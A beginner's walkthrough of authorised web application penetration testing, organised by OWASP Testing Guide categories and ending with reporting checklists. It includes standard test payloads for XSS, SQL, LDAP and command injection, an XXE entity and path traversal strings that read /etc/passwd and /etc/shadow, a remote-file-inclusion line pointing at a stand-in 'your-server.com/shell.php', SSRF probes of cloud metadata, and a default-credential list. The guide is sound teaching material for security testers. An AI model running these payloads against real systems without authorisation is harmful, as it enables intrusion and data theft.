# 🌐 Penetration Testing Walkthrough — OWASP Testing Guide
**OWASP Testing Guide v4.2 — Web Application Penetration Test Field Guide for Beginners**

> **What is the OWASP Testing Guide?**
> The Open Web Application Security Project (OWASP) Testing Guide is the most widely used framework for testing web application security. It covers specific test cases organised into categories. This guide walks you through it step by step for every web application engagement.

> **When to use this guide vs PTES:**
> Use this guide when your engagement is focused on **web applications**. Use the PTES guide for network, infrastructure, Active Directory, or full red team engagements. Many engagements use both.

---

## The OWASP Testing Framework

The OWASP Testing Guide is structured around **test categories**, each containing specific test cases with IDs (e.g. OTG-INFO-001). This guide covers the most important ones for a standard web application pentest.

---

## PRE-ENGAGEMENT

Before testing any web application, complete these steps:

- [ ] Obtain written authorisation specifying the target URL(s)
- [ ] Confirm testing hours with the client
- [ ] Set up Burp Suite and configure browser proxy
- [ ] Create a project folder:

```bash
mkdir -p ~/engagements/[CLIENT]-[DATE]-webapp/{recon,burp,scans,evidence,report}
```

- [ ] Start Burp Suite and set up your browser to proxy through `127.0.0.1:8080`
- [ ] Enable Burp Suite logging: Project Options → Output → save to file
- [ ] Open your note-taking tool and create sections for each test category below

---

## CATEGORY 1 — Information Gathering

> **Goal:** Learn everything about the application before attacking it. The more you know, the better targeted your attacks will be.

---

### OTG-INFO-001 — Conduct Search Engine Discovery

Use search engines to find information about the target that has been indexed publicly.

**Steps:**
```
1. Open Google and search: site:target.com
2. Note every subdomain and page that appears
3. Search for: site:target.com filetype:pdf OR filetype:doc OR filetype:xls
4. Search for: site:target.com inurl:login OR inurl:admin OR inurl:dashboard
5. Search for: "target.com" "error" OR "exception" OR "stack trace"
6. Check Wayback Machine: https://web.archive.org/web/*/target.com
```

**What to record:** Subdomains, interesting files, exposed login pages, technology leaks from error messages.

---

### OTG-INFO-002 — Fingerprint Web Server

Identify the web server software and version.

```bash
# Check response headers
curl -I https://target.com

# Look for: Server, X-Powered-By, X-AspNet-Version headers

# Use WhatWeb
whatweb https://target.com

# Look for version in error pages
curl https://target.com/doesnotexist
```

**What to record:** Server software (Apache, Nginx, IIS), version numbers, framework (PHP, ASP.NET, Django).

**Why it matters:** Specific versions may have known CVEs you can exploit.

---

### OTG-INFO-003 — Review Webserver Metafiles

Check files that reveal information about the application structure.

```bash
# Check robots.txt — often reveals hidden paths
curl https://target.com/robots.txt

# Check sitemap
curl https://target.com/sitemap.xml

# Check security.txt
curl https://target.com/.well-known/security.txt

# Check humans.txt (sometimes reveals tech stack or team info)
curl https://target.com/humans.txt
```

**What to record:** Any paths listed in robots.txt that are disallowed — these are often the most interesting targets.

---

### OTG-INFO-004 — Enumerate Application Entry Points

Map every input point in the application. These are your attack surface.

**Steps in Burp Suite:**
```
1. Set browser to proxy through Burp Suite
2. Browse the entire application — click every link, button, and form
3. Log in with test credentials if available
4. Browse all authenticated functionality
5. Open Burp Suite → Target → Site Map
6. Review every request captured
```

**What to look for:**
- All forms (login, search, registration, contact, upload)
- All URL parameters (`?id=1`, `?page=about`, `?user=admin`)
- All API endpoints (`/api/v1/users`, `/api/products`)
- HTTP methods used (GET, POST, PUT, DELETE)
- Cookies set by the application
- Hidden form fields

**What to record:** Export the Burp Suite site map. List all unique parameters found.

---

### OTG-INFO-005 — Identify Application Entry Points

Map the technology stack in detail.

```bash
# Check JavaScript files for framework info
curl https://target.com | grep -i "react\|angular\|vue\|jquery"

# Check for common CMS indicators
curl https://target.com/wp-login.php     # WordPress
curl https://target.com/administrator    # Joomla
curl https://target.com/user/login       # Drupal

# Check cookies for framework hints
# PHPSESSID = PHP
# JSESSIONID = Java
# ASP.NET_SessionId = ASP.NET
# laravel_session = Laravel
```

---

### OTG-INFO-006 — Identify Application Frameworks

Look at JavaScript libraries and frameworks used.

**In your browser:**
```
1. Open Developer Tools (F12)
2. Go to Sources/Debugger tab
3. Look at JavaScript files loaded
4. Look for version comments in JS files
5. Install Wappalyzer browser extension for automatic detection
```

---

## CATEGORY 2 — Configuration and Deployment Management Testing

> **Goal:** Find misconfigurations in how the application and server are set up. Misconfigurations are common and often high-impact.

---

### OTG-CONFIG-001 — Test Network/Infrastructure Configuration

Check if the server exposes unnecessary services or default configurations.

```bash
# Full port scan
nmap -p- --min-rate 5000 target.com -oA scans/nmap-full

# Check for default files
gobuster dir -u https://target.com -w /usr/share/seclists/Discovery/Web-Content/common.txt

# Check for backup files (common misconfigurations)
gobuster dir -u https://target.com -w /usr/share/seclists/Discovery/Web-Content/backup-filenames.txt -x bak,backup,old,orig,copy,.bak,.backup
```

---

### OTG-CONFIG-002 — Test Application Platform Configuration

Check for default or sample files left on the server.

```bash
# Common paths to check
curl https://target.com/phpinfo.php
curl https://target.com/test.php
curl https://target.com/info.php
curl https://target.com/.env           # Laravel/Node.js config — often contains DB passwords!
curl https://target.com/.git/HEAD      # Exposed git repository
curl https://target.com/config.php.bak
curl https://target.com/web.config     # IIS config
```

**Critical find:** If `.env` or `.git` are accessible, this is typically a Critical finding. Stop and document immediately.

---

### OTG-CONFIG-003 — Test File Extension Handling

Check how the server handles different file types.

**Steps:**
```
1. Find a file upload function (if present)
2. Try uploading files with different extensions:
   - .php, .php5, .phtml (PHP shells)
   - .asp, .aspx (ASP shells)
   - .svg (can contain XSS)
   - .html (can contain XSS)
3. Check if uploaded files are executed or just served
```

---

### OTG-CONFIG-006 — Test HTTP Methods

Check which HTTP methods are enabled on the server.

```bash
# Test HTTP methods
curl -X OPTIONS https://target.com -v
nmap --script http-methods target.com

# If PUT or DELETE are enabled, this is a finding
# Try to upload a file via PUT
curl -X PUT https://target.com/test.txt -d "test content"
```

---

### OTG-CONFIG-007 — Test HTTP Strict Transport Security

Check security headers.

```bash
curl -I https://target.com | grep -i "strict-transport\|content-security\|x-frame\|x-content-type\|x-xss"
```

**Missing headers to flag as findings:**

| Header | Why it matters |
|--------|--------------|
| `Strict-Transport-Security` | Forces HTTPS, prevents downgrade attacks |
| `Content-Security-Policy` | Prevents XSS by restricting script sources |
| `X-Frame-Options` | Prevents clickjacking |
| `X-Content-Type-Options: nosniff` | Prevents MIME type sniffing |
| `Referrer-Policy` | Controls referrer header leakage |

---

## CATEGORY 3 — Identity Management Testing

> **Goal:** Find weaknesses in how the application handles user accounts and roles.

---

### OTG-IDENT-004 — Testing for Account Enumeration

Can you tell whether a username exists based on the application's response?

**Steps:**
```
1. Go to the login page
2. Enter a valid username with a wrong password → note the error message
3. Enter an invalid username with a wrong password → note the error message
4. If the messages are different, the application leaks valid usernames

Valid error:   "Invalid password"        ← leaks that username exists
Secure error:  "Invalid username or password"  ← safe, doesn't confirm username
```

**Also test:**
- Registration page (does it say "email already in use"?)
- Forgot password page (does it confirm if email exists?)

---

## CATEGORY 4 — Authentication Testing

> **Goal:** Test every aspect of how the application verifies who you are.

---

### OTG-AUTHN-001 — Testing for Credentials Transported over an Encrypted Channel

Verify that credentials are never sent over HTTP (unencrypted).

```bash
# Check if login form POSTs to HTTP or HTTPS
# In Burp Suite, intercept the login request
# Look at the URL — it must be https://

# Also check: does the site redirect HTTP to HTTPS?
curl -I http://target.com
```

---

### OTG-AUTHN-002 — Testing for Default Credentials

Try common default credentials on all login panels.

**Common defaults to try:**
```
admin:admin
admin:password
admin:123456
admin:admin123
admin:[blank]
root:root
root:toor
administrator:password
guest:guest
test:test
```

**Don't forget:**
- Router/network device admin panels
- CMS admin panels (WordPress, Joomla, Drupal)
- Database admin interfaces (phpMyAdmin, Adminer)
- Application monitoring tools (Jenkins, Grafana)

---

### OTG-AUTHN-003 — Testing for Weak Lock Out Mechanism

Does the application lock accounts after failed login attempts?

**Steps:**
```
1. Try 5–10 incorrect passwords on a known account
2. Observe: does the account get locked? Is there a CAPTCHA? Does it slow down?
3. If there is no lockout after 10+ attempts → flag as finding (allows brute force)
```

---

### OTG-AUTHN-004 — Testing for Bypassing Authentication Schema

Can you access authenticated pages without logging in?

**Steps:**
```
1. Log in and note URLs of authenticated pages
2. Log out completely
3. Try to access those URLs directly in a new browser tab
4. If you can access them without being redirected to login → authentication bypass
```

**Also test:**
- Change URL parameters (`?user=admin` → `?user=2`)
- Remove the session cookie and retry the request
- Use Burp Suite to replay authenticated requests without the session cookie

---

### OTG-AUTHN-007 — Testing for Weak Password Policy

What passwords does the application accept?

**Steps:**
```
1. Go to the registration or password change page
2. Try to set these passwords:
   - a (single character)
   - 1234 (only numbers)
   - password (common word)
   - [same as username]
3. Note the minimum length and complexity requirements
4. If the app accepts passwords under 8 characters with no complexity → finding
```

---

## CATEGORY 5 — Authorisation Testing

> **Goal:** Test whether users can access things they shouldn't be able to.

---

### OTG-AUTHZ-001 — Testing Directory Traversal / File Include

Can you read files outside the web root by manipulating path parameters?

```bash
# In URL parameters or form fields that reference files, try:
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
....//....//....//etc/passwd
%252e%252e%252fetc%252fpasswd

# Example vulnerable URL:
https://target.com/download?file=report.pdf
# Try:
https://target.com/download?file=../../../etc/passwd
```

---

### OTG-AUTHZ-002 — Testing for Bypassing Authorisation Schema (IDOR)

Can you access another user's data by changing an identifier?

**Steps:**
```
1. Log in as User A
2. Perform an action that has an ID in the URL or request body
   Example: https://target.com/invoice?id=1042
3. Change the ID to another number:
   https://target.com/invoice?id=1041
4. If you see another user's data → Insecure Direct Object Reference (IDOR)
```

**Where to test for IDOR:**
- Profile pages
- Order/invoice views
- File downloads
- Message inboxes
- API endpoints (`/api/users/123`)

**Tip:** Use Burp Suite Repeater to quickly test different ID values.

---

### OTG-AUTHZ-003 — Testing for Privilege Escalation

Can a low-privileged user perform admin actions?

**Steps:**
```
1. Log in as a regular user
2. Intercept an admin request in Burp Suite (if you have an admin account for testing)
3. Replace the admin session cookie with your regular user session cookie
4. Forward the request — if it works, you have privilege escalation
```

---

## CATEGORY 6 — Session Management Testing

> **Goal:** Test how the application manages sessions and whether sessions can be hijacked or forged.

---

### OTG-SESS-001 — Testing for Session Management Schema

Examine the session token.

**Steps in Burp Suite:**
```
1. Log in to the application
2. Note your session cookie value
3. Log out, log in again — has the session token changed? (It must)
4. Open Burp Suite → Sequencer → feed it the session token
5. Run the analysis — is the token sufficiently random?
```

**Red flags:**
- Session token contains username or user ID in plain text
- Session token is sequential (user1=abc001, user2=abc002)
- Session token is very short (< 128 bits)
- Token does not change after login

---

### OTG-SESS-002 — Testing for Cookies Attributes

Check cookie security flags.

```bash
# In Burp Suite, look at the Set-Cookie header in login response
# Check for these flags:
```

| Flag | What it does | Missing = finding? |
|------|-------------|-------------------|
| `HttpOnly` | Prevents JavaScript from reading the cookie | Yes — enables XSS cookie theft |
| `Secure` | Cookie only sent over HTTPS | Yes — enables theft over HTTP |
| `SameSite=Strict` or `Lax` | Prevents CSRF | Missing SameSite is a finding |

---

### OTG-SESS-004 — Testing for Exposed Session Variables

Are session tokens exposed in URLs?

```
Look for session tokens in:
- URL parameters: https://target.com/dashboard?session=abc123
- Referrer headers (if URL contains token, it leaks to linked sites)
- Browser history
```

---

### OTG-SESS-006 — Testing for Cross Site Request Forgery (CSRF)

Can an attacker trick a user into performing actions without their knowledge?

**Steps:**
```
1. Find a state-changing request (change email, change password, make purchase)
2. In Burp Suite, right-click the request → Engagement Tools → Generate CSRF PoC
3. Check if the request includes a CSRF token
4. If no CSRF token → application is likely vulnerable
5. Test by removing the CSRF token and replaying the request — does it succeed?
```

---

## CATEGORY 7 — Input Validation Testing

> **Goal:** Find injection vulnerabilities. This is often the most impactful category.

---

### OTG-INPVAL-001 — Testing for Reflected Cross Site Scripting (XSS)

Does user input get reflected in the page without being sanitised?

**Basic test payloads:**
```javascript
// Start with these — they're safe and obvious
<script>alert(1)</script>
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
```

**Where to test:**
- Search boxes
- URL parameters (`?q=`, `?search=`, `?name=`)
- Error messages (does your input appear in the 404 page?)
- HTTP headers (User-Agent, Referer)

**Steps:**
```
1. Find an input that reflects output back to you
2. Enter: test123xss and find where it appears on the page
3. Try injecting: <b>test123xss</b> — does it render as bold?
4. If HTML renders, try a script tag
5. Use Burp Suite Repeater to test payloads systematically
```

---

### OTG-INPVAL-002 — Testing for Stored Cross Site Scripting

Does malicious input get stored and executed when other users view it?

**Where to test:**
- Comment boxes
- Profile fields (name, bio, address)
- Forum/message board posts
- File names
- Product reviews

**Impact:** Stored XSS is typically High severity because it affects every user who views the page.

---

### OTG-INPVAL-005 — Testing for SQL Injection

Can you manipulate database queries through user input?

**Basic test payloads:**
```sql
-- In any input field or URL parameter, try:
'
''
`
')
'))
' OR '1'='1
' OR 1=1--
' OR 1=1#
admin'--
1 AND 1=1
1 AND 1=2
1' AND '1'='1
```

**How to interpret responses:**
```
- Application error message mentioning SQL → likely vulnerable
- Different response between AND 1=1 and AND 1=2 → likely vulnerable
- Blank page or unusual response → investigate further
- Same response always → probably not vulnerable at this point
```

**Automated testing:**
```bash
# Test a URL parameter
sqlmap -u "https://target.com/product?id=1" --dbs

# Test a POST login form
sqlmap -u "https://target.com/login" --data="username=test&password=test" --dbs

# With Burp Suite request file
sqlmap -r burp-request.txt --dbs
```

---

### OTG-INPVAL-006 — Testing for LDAP Injection

If the application uses LDAP for authentication (common in corporate environments), test for LDAP injection.

**Payloads to try in login fields:**
```
*
)(cn=*
*)(uid=*))(|(uid=*
admin)(&)
```

---

### OTG-INPVAL-007 — Testing for XML Injection / XXE

If the application accepts XML input, test for XML External Entity (XXE) injection.

**Basic XXE payload:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><user>&xxe;</user></root>
```

**Where to test:** Any feature that accepts XML, SOAP web services, file upload (SVG, DOCX files contain XML).

---

### OTG-INPVAL-010 — Testing for File Inclusion

Can you include local or remote files through a parameter?

**Payloads:**
```
# Local File Inclusion (LFI)
?page=../../../etc/passwd
?file=../../../etc/shadow
?template=../../../var/log/apache2/access.log

# Remote File Inclusion (RFI) — if include() fetches remote URLs
?page=http://your-server.com/shell.php
```

---

### OTG-INPVAL-011 — Testing for Command Injection

Can you inject operating system commands?

**Payloads:**
```bash
# Try these in any input that might be processed by the OS
# (ping tools, DNS lookups, file conversion tools, image processors)

; whoami
| whoami
&& whoami
`whoami`
$(whoami)
; sleep 5      # Time-based detection (if page delays 5 seconds, it's vulnerable)
| sleep 5
```

---

### OTG-INPVAL-016 — Testing for HTTP Splitting/Smuggling

Advanced test — inject newlines into HTTP headers.

```
In any header value or URL parameter, try:
%0d%0aSet-Cookie: injected=value
%0d%0a%0d%0a<html>injected</html>
```

---

## CATEGORY 8 — Error Handling

> **Goal:** Check what information the application leaks in error messages.

---

### OTG-ERR-001 — Analysis of Error Codes

Trigger errors and see what is revealed.

**Ways to trigger errors:**
```
1. Enter special characters: ' " < > { } \ /
2. Submit empty required fields
3. Use unexpected data types (letters where numbers expected)
4. Access non-existent pages: /doesnotexist123
5. Manipulate URL IDs: /product/99999999
6. Send malformed JSON/XML to API endpoints
```

**What to look for in error messages:**
- Database type and version (MySQL 5.7.x, PostgreSQL 12)
- File paths on the server (`/var/www/html/app/models/User.php`)
- Stack traces with function names and line numbers
- Internal IP addresses
- Software versions

All of these are findings (typically Low to Medium severity).

---

## CATEGORY 9 — Cryptography Testing

> **Goal:** Check that sensitive data is properly encrypted in transit and at rest.

---

### OTG-CRYPST-001 — Testing for Weak SSL/TLS

```bash
# Check SSL/TLS configuration
sslscan target.com
testssl.sh target.com

# Look for:
# - TLS 1.0 or 1.1 enabled (should be disabled)
# - SSLv2 or SSLv3 enabled (definitely a finding)
# - Weak cipher suites (RC4, DES, 3DES, NULL)
# - Expired or self-signed certificates
# - BEAST, POODLE, HEARTBLEED, ROBOT vulnerabilities
```

---

### OTG-CRYPST-002 — Testing for Padding Oracle

Advanced cryptographic test — if the application uses block cipher encryption, test for padding oracle vulnerabilities using `PadBuster`.

---

## CATEGORY 10 — Business Logic Testing

> **Goal:** Find flaws in how the application's logic works — these are often unique to the application and cannot be found by scanners.

---

### OTG-BUSLOGIC-001 to 009 — Business Logic Vulnerabilities

Business logic flaws require creative thinking. Ask yourself: *what is this feature supposed to do, and how could I abuse it?*

**Examples to test:**

**Price manipulation:**
```
1. Add a product to your cart
2. Intercept the checkout request in Burp Suite
3. Modify the price parameter to a lower value (or negative value)
4. Does the application accept the modified price?
```

**Workflow bypass:**
```
1. Map the application's multi-step process (e.g. checkout: step 1 → 2 → 3)
2. Try to skip directly to step 3 without completing steps 1 and 2
3. Can you complete a transaction without payment?
```

**Quantity manipulation:**
```
1. Add item to cart with quantity 1
2. Modify quantity to -1 in Burp Suite
3. Does the total become negative (credit)?
```

**Race conditions:**
```
1. Find a limited-use action (use a promo code, claim a reward)
2. Use Burp Suite Intruder to send the same request 20 times simultaneously
3. Does the limit get bypassed due to a race condition?
```

---

## OWASP Top 10 Coverage Checklist

Use this to ensure you've covered the OWASP Top 10 (2021):

- [ ] **A01 — Broken Access Control** — IDOR, path traversal, privilege escalation
- [ ] **A02 — Cryptographic Failures** — SSL/TLS, weak hashing, sensitive data in transit
- [ ] **A03 — Injection** — SQL, LDAP, Command, XXE
- [ ] **A04 — Insecure Design** — Business logic flaws, missing security controls
- [ ] **A05 — Security Misconfiguration** — Default credentials, exposed .env, verbose errors
- [ ] **A06 — Vulnerable & Outdated Components** — Check versions vs CVE database
- [ ] **A07 — Identification & Authentication Failures** — Weak passwords, no MFA, session fixation
- [ ] **A08 — Software & Data Integrity Failures** — CI/CD pipeline security, unverified updates
- [ ] **A09 — Security Logging & Monitoring Failures** — Test if attacks are detected and logged
- [ ] **A10 — Server-Side Request Forgery (SSRF)** — Test URL parameters that fetch remote content

---

## SSRF Quick Test

**OTG-SSRF — Server-Side Request Forgery**

```bash
# Look for parameters that fetch URLs:
?url=https://example.com
?webhook=https://example.com
?fetch=https://example.com
?proxy=https://example.com

# Test with your Burp Collaborator URL or canary token:
?url=https://your-burp-collaborator-id.burpcollaborator.net

# Test for internal access:
?url=http://127.0.0.1:80
?url=http://169.254.169.254/latest/meta-data/   # AWS metadata endpoint
?url=http://192.168.1.1/admin
```

**If the server makes a request to your Burp Collaborator → SSRF confirmed.**

---

## Reporting Your OWASP Findings

When using the report tool, map your findings to their OWASP categories:

| Finding | OWASP Category | CWE |
|---------|---------------|-----|
| SQL Injection | A03 — Injection | CWE-89 |
| XSS | A03 — Injection | CWE-79 |
| IDOR | A01 — Broken Access Control | CWE-639 |
| Missing security headers | A05 — Misconfiguration | CWE-693 |
| Weak password policy | A07 — Auth Failures | CWE-521 |
| Path traversal | A01 — Broken Access Control | CWE-22 |
| XXE | A03 — Injection | CWE-611 |
| CSRF | A01 — Broken Access Control | CWE-352 |
| SSRF | A10 — SSRF | CWE-918 |
| Command injection | A03 — Injection | CWE-78 |

Include the OWASP category and CWE ID in your finding's References field in the report.

---

## Quick Reference — Burp Suite Workflow

```
1. Set proxy: Burp → 127.0.0.1:8080, Browser → 127.0.0.1:8080
2. Browse entire application to populate Site Map
3. Use Repeater for manual request manipulation
4. Use Intruder for brute force and fuzzing
5. Use Scanner (Pro) for automated discovery
6. Use Collaborator for out-of-band testing (SSRF, XXE, blind injection)
7. Export project file at end of engagement
```

---

## End of Engagement Checklist

- [ ] All OWASP Top 10 categories tested
- [ ] All input fields tested for injection
- [ ] Authentication fully tested
- [ ] Session management tested
- [ ] All findings manually verified (no unconfirmed scanner results)
- [ ] Evidence (screenshots, Burp requests) saved for every finding
- [ ] CVSS scores calculated
- [ ] OWASP category and CWE mapped to each finding
- [ ] Report Tool completed using Guide 1 (Report Field Helper)
- [ ] Report reviewed before delivery

---

*OWASP Testing Guide Walkthrough v1.0 — For beginner penetration testers*
*Reference: https://owasp.org/www-project-web-security-testing-guide/*
